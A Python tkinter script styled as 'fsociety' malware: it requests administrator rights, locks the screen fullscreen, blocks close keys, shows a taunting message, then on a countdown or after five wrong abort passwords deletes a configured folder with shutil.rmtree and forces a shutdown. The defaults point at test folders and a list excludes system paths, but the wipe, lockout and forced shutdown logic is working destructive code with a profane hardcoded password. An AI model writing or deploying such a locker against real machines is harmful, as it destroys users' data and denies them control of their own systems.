import ctypes
import os
import shutil
import subprocess
import sys
import tkinter as tk

# ==========================================
# SELECT YOUR PATH IN CODE:
TARGET_CHOICES = [
    r"C:\Users\YourName\Desktop\test1",
    r"C:\Users\YourName\Desktop\test2",
    r"C:\Users\YourName\Documents\temp_wipe",
]
SELECTED_INDEX = 0  # Change 0, 1, 2... or override with TARGET_PATH below
TARGET_PATH = TARGET_CHOICES[SELECTED_INDEX]

ABORT_PASS = "fuckpeoplewhodontcareaboutminors"
MAX_ATTEMPTS = 5
LOCKOUT_TRIGGERS_TIMEOUT = True  # Set False to only disable input until timer ends
COUNTDOWN_SECONDS = 10
WIPE_LEAD_SECONDS = 5  # Delete target when remaining_seconds reaches this (at least 5)
DISPLAY_TEXT = "Oh noes! u Have Ranned A Malware. What Should You Do? Theres Nothing U Can Do. Enjoy Your Fate Your System Is fucked"

ARM_FLAG = "/var/lib/fsociety/armed"

UNSAFE_PATHS = {
    "/",
    "/home",
    "/usr",
    "/etc",
    "/var",
    "/bin",
    "/sbin",
    "/boot",
    "/dev",
    "/proc",
    "/sys",
    os.path.abspath(os.path.expanduser("~")),
}
# ==========================================


def ensure_admin():
    if os.name == "nt":
        try:
            is_admin = bool(ctypes.windll.shell32.IsUserAnAdmin())
        except Exception:
            is_admin = False

        if not is_admin:
            if getattr(sys, "frozen", False):
                exe = sys.executable
                args = sys.argv[1:]
            else:
                exe = sys.executable
                args = sys.argv

            params = subprocess.list2cmdline(args)
            rc = ctypes.windll.shell32.ShellExecuteW(
                None, "runas", exe, params, None, 1
            )
            if rc > 32:
                sys.exit(0)
            print("[ERROR] Administrator privileges were declined or failed.", flush=True)
    elif hasattr(os, "geteuid") and os.geteuid() != 0:
        print("[WARN] Not running as root; wipe or shutdown may be denied.", flush=True)


class FsocietyTimerApp:

    def __init__(self, root):
        self.root = root
        self.root.title("fsociety")
        self.root.configure(bg="#000000")

        self.target_path = TARGET_PATH
        self.remaining_seconds = COUNTDOWN_SECONDS
        self.wipe_lead_seconds = max(5, WIPE_LEAD_SECONDS)
        self.wiped_target = False
        self.shutdown_started = False
        self.failed_attempts = 0
        self.locked_out = False
        self.after_id = None
        self.cancelled = False
        self._enforcing = False

        self.lock_fullscreen()
        self.bind_blocked_keys()
        self.root.protocol("WM_DELETE_WINDOW", self._block_key)
        self.root.bind("<Configure>", self._on_configure)
        self.root.bind("<FocusOut>", self._enforce_fullscreen)

        container = tk.Frame(root, bg="#000000", highlightthickness=0, bd=0)
        container.place(relx=0.5, rely=0.5, anchor=tk.CENTER)

        # Clean word-wrapped display text with smooth line spacing
        self.display_label = tk.Label(
            container,
            text=self._normalize_text(DISPLAY_TEXT),
            font=("Courier New", 24, "bold"),
            fg="#f0f0f0",
            bg="#000000",
            justify=tk.CENTER,
            wraplength=900,
            highlightthickness=0,
            bd=0,
        )
        self.display_label.pack(pady=(0, 16))

        # Timer smaller than the text
        self.timer_label = tk.Label(
            container,
            text=self._format_time(self.remaining_seconds),
            font=("Courier New", 16),
            fg="#a0a0a0",
            bg="#000000",
            highlightthickness=0,
            bd=0,
        )
        self.timer_label.pack(pady=(0, 20))

        # Visible password input
        self.abort_entry = tk.Entry(
            container,
            font=("Courier New", 18),
            bg="#000000",
            fg="#ffffff",
            disabledbackground="#000000",
            disabledforeground="#555555",
            insertbackground="#ffffff",
            justify=tk.CENTER,
            width=22,
            relief=tk.FLAT,
            bd=0,
            highlightthickness=0,
        )
        self.abort_entry.pack(ipady=6)
        self.abort_entry.bind("<Return>", self.cancel_and_exit)
        self.abort_entry.bind("<KP_Enter>", self.cancel_and_exit)

        # Attempt status feedback
        self.status_label = tk.Label(
            container,
            text="",
            font=("Courier New", 12),
            fg="#a0a0a0",
            bg="#000000",
            highlightthickness=0,
            bd=0,
        )
        self.status_label.pack(pady=(10, 0))

        self.root.after(100, self._update_display_wrap)
        self.root.after(100, self.start_timer)

    def _abs_target(self):
        return os.path.abspath(os.path.expanduser(self.target_path)) if self.target_path else ""

    @staticmethod
    def _to_fs_path(abs_target):
        if os.name == "nt" and abs_target and not abs_target.startswith("\\\\?\\"):
            return "\\\\?\\" + abs_target
        return abs_target

    def _is_safe_target(self, abs_target):
        norm = os.path.normcase(os.path.normpath(abs_target)) if abs_target else ""
        unsafe_norm = {os.path.normcase(os.path.normpath(p)) for p in UNSAFE_PATHS}
        return bool(norm) and norm not in unsafe_norm

    @staticmethod
    def _normalize_text(text):
        paragraphs = [" ".join(line.split()) for line in text.splitlines()]
        return "\n".join(line for line in paragraphs if line)

    @staticmethod
    def _format_time(seconds):
        minutes, secs = divmod(max(0, seconds), 60)
        return f"{minutes:02d}:{secs:02d}"

    def _update_display_wrap(self):
        if not self.display_label.winfo_exists():
            return

        screen_w = max(360, min(self.root.winfo_width() - 120, 1080))
        screen_h = max(240, self.root.winfo_height() - 260)

        cleaned = self._normalize_text(DISPLAY_TEXT)
        font_size = 24

        while font_size > 13:
            approx_char_w = max(8, font_size * 0.62)
            max_chars = max(12, int(screen_w / approx_char_w))

            wrapped_parts = []
            for para in cleaned.splitlines():
                words = para.split(" ")
                safe_words = []
                for w in words:
                    if len(w) > max_chars:
                        safe_words.extend(
                            w[i : i + max_chars] for i in range(0, len(w), max_chars)
                        )
                    else:
                        safe_words.append(w)
                wrapped_parts.append(" ".join(safe_words))

            candidate = "\n".join(wrapped_parts)
            estimated_lines = sum(
                max(1, (len(p) + max_chars - 1) // max_chars)
                for p in wrapped_parts
            )
            line_h = font_size * 1.45

            if estimated_lines * line_h <= screen_h:
                self.display_label.config(
                    text=candidate,
                    font=("Courier New", font_size, "bold"),
                    wraplength=screen_w,
                )
                return
            font_size -= 2

        self.display_label.config(
            text=cleaned,
            font=("Courier New", 13, "bold"),
            wraplength=screen_w,
        )

    def lock_fullscreen(self):
        self.root.attributes("-fullscreen", True)
        self.root.attributes("-topmost", True)
        self.root.focus_force()

    def bind_blocked_keys(self):
        blocked_events = [
            "<F4>",
            "<KeyPress-F4>",
            "<KeyRelease-F4>",
            "<Alt-F4>",
            "<Alt-Key-F4>",
            "<Control-F4>",
            "<Control-Key-F4>",
            "<Shift-F4>",
            "<Shift-Key-F4>",
            "<Mod1-F4>",
            "<Mod1-Key-F4>",
            "<Alt_L>",
            "<Alt_R>",
            "<KeyPress-Alt_L>",
            "<KeyPress-Alt_R>",
            "<KeyRelease-Alt_L>",
            "<KeyRelease-Alt_R>",
            "<Alt-Key>",
            "<Mod1-Key>",
            "<ISO_Left_Tab>",
        ]
        for seq in blocked_events:
            try:
                self.root.bind_all(seq, self._block_key)
            except tk.TclError:
                pass

    def _block_key(self, event=None):
        if self.abort_entry.winfo_exists() and not self.locked_out:
            self.abort_entry.focus_set()
        return "break"

    def _on_configure(self, event=None):
        self._enforce_fullscreen(event)
        self._update_display_wrap()

    def _enforce_fullscreen(self, event=None):
        if self._enforcing or self.cancelled:
            return
        self._enforcing = True
        try:
            if not self.root.attributes("-fullscreen"):
                self.root.attributes("-fullscreen", True)
            self.root.attributes("-topmost", True)
        finally:
            self._enforcing = False

    def set_wipe_flag(self, armed: bool, target_path: str = ""):
        try:
            if armed:
                os.makedirs(os.path.dirname(ARM_FLAG), exist_ok=True)
                with open(ARM_FLAG, "w", encoding="utf-8") as f:
                    f.write(f"{target_path}\n")
                print(f"[LOG] Armed wipe flag for: {target_path}", flush=True)
            elif os.path.exists(ARM_FLAG):
                os.remove(ARM_FLAG)
                print("[LOG] Disarmed wipe flag.", flush=True)
        except PermissionError:
            print(f"[ERROR] Permission denied writing {ARM_FLAG}.", flush=True)

    def _lock_attempts(self):
        self.locked_out = True
        self.abort_entry.delete(0, tk.END)
        self.abort_entry.config(state=tk.DISABLED)
        self.status_label.config(text="attempts exhausted", fg="#ff4444")
        print(f"[LOG] Max abort attempts ({MAX_ATTEMPTS}) reached.", flush=True)

        if LOCKOUT_TRIGGERS_TIMEOUT:
            if self.after_id is not None:
                self.root.after_cancel(self.after_id)
                self.after_id = None
            self.remaining_seconds = 0
            self.timer_label.config(text="00:00")
            self.execute_on_timeout()

    def cancel_and_exit(self, event=None):
        if self.locked_out:
            return "break"

        typed = self.abort_entry.get().strip()
        if typed != ABORT_PASS:
            self.failed_attempts += 1
            attempts_left = MAX_ATTEMPTS - self.failed_attempts
            self.abort_entry.delete(0, tk.END)
            print(
                f"[LOG] Failed abort attempt {self.failed_attempts}/{MAX_ATTEMPTS}.",
                flush=True,
            )

            if attempts_left <= 0:
                self._lock_attempts()
            else:
                self.status_label.config(
                    text=f"invalid pass ({attempts_left} left)",
                    fg="#ff4444",
                )
                self.abort_entry.focus_set()
            return "break"

        self.cancelled = True
        if self.after_id is not None:
            self.root.after_cancel(self.after_id)
            self.after_id = None
        self.set_wipe_flag(False)
        print("[LOG] Deletion aborted by user.", flush=True)
        self.root.destroy()
        return "break"

    def start_timer(self):
        abs_target = self._abs_target()
        if not self._is_safe_target(abs_target):
            print(f"[ERROR] Unsafe or empty target path: {abs_target}", flush=True)
            self.abort_entry.focus_set()
            return

        if self.after_id is not None:
            self.root.after_cancel(self.after_id)
            self.after_id = None

        self.cancelled = False
        self.wiped_target = False
        self.shutdown_started = False
        self.failed_attempts = 0
        self.locked_out = False
        self.abort_entry.config(state=tk.NORMAL)
        self.status_label.config(text="")
        self.remaining_seconds = COUNTDOWN_SECONDS
        self.timer_label.config(text=self._format_time(self.remaining_seconds))
        self.abort_entry.focus_set()

        if self.remaining_seconds <= self.wipe_lead_seconds:
            self._delete_target_now(abs_target)

        self.after_id = self.root.after(1000, self.update_countdown)

    def update_countdown(self):
        self.after_id = None
        if self.cancelled:
            return

        self.remaining_seconds -= 1
        self.timer_label.config(text=self._format_time(self.remaining_seconds))

        abs_target = self._abs_target()
        if (
            not self.wiped_target
            and self.remaining_seconds <= self.wipe_lead_seconds
            and self.remaining_seconds > 0
        ):
            self._delete_target_now(abs_target)

        if self.remaining_seconds > 0:
            self.after_id = self.root.after(1000, self.update_countdown)
        else:
            self.execute_on_timeout()

    def _delete_target_now(self, abs_target):
        if self.wiped_target:
            return

        if not self._is_safe_target(abs_target):
            print(f"[ERROR] Refused unsafe target: {abs_target}", flush=True)
            return

        self.wiped_target = True
        fs_target = self._to_fs_path(abs_target)

        if not os.path.exists(fs_target) and not os.path.islink(fs_target):
            print(f"[LOG] Target absent, skipped: {abs_target}", flush=True)
            return

        try:
            if os.path.isfile(fs_target) or os.path.islink(fs_target):
                os.remove(fs_target)
            elif os.path.isdir(fs_target):
                shutil.rmtree(fs_target)
            print(f"[LOG] Wiped before shutdown: {abs_target}", flush=True)
        except Exception as e:
            print(f"[ERROR] Failed to delete: {e}", flush=True)

    def execute_on_timeout(self):
        if self.cancelled or self.shutdown_started:
            return

        abs_target = self._abs_target()
        if not self._is_safe_target(abs_target):
            print(f"[ERROR] Refused unsafe target: {abs_target}", flush=True)
            return

        self._delete_target_now(abs_target)
        self.set_wipe_flag(False)
        self.shutdown_started = True

        cmd = (
            ["shutdown", "/s", "/f", "/t", "0"]
            if os.name == "nt"
            else ["systemctl", "poweroff"]
        )

        try:
            subprocess.Popen(cmd)
            print(f"[LOG] Shutdown requested via {' '.join(cmd)}.", flush=True)
        except Exception as e:
            print(f"[ERROR] Failed to trigger shutdown: {e}", flush=True)


if __name__ == "__main__":
    ensure_admin()
    root = tk.Tk()
    app = FsocietyTimerApp(root)
    root.mainloop()
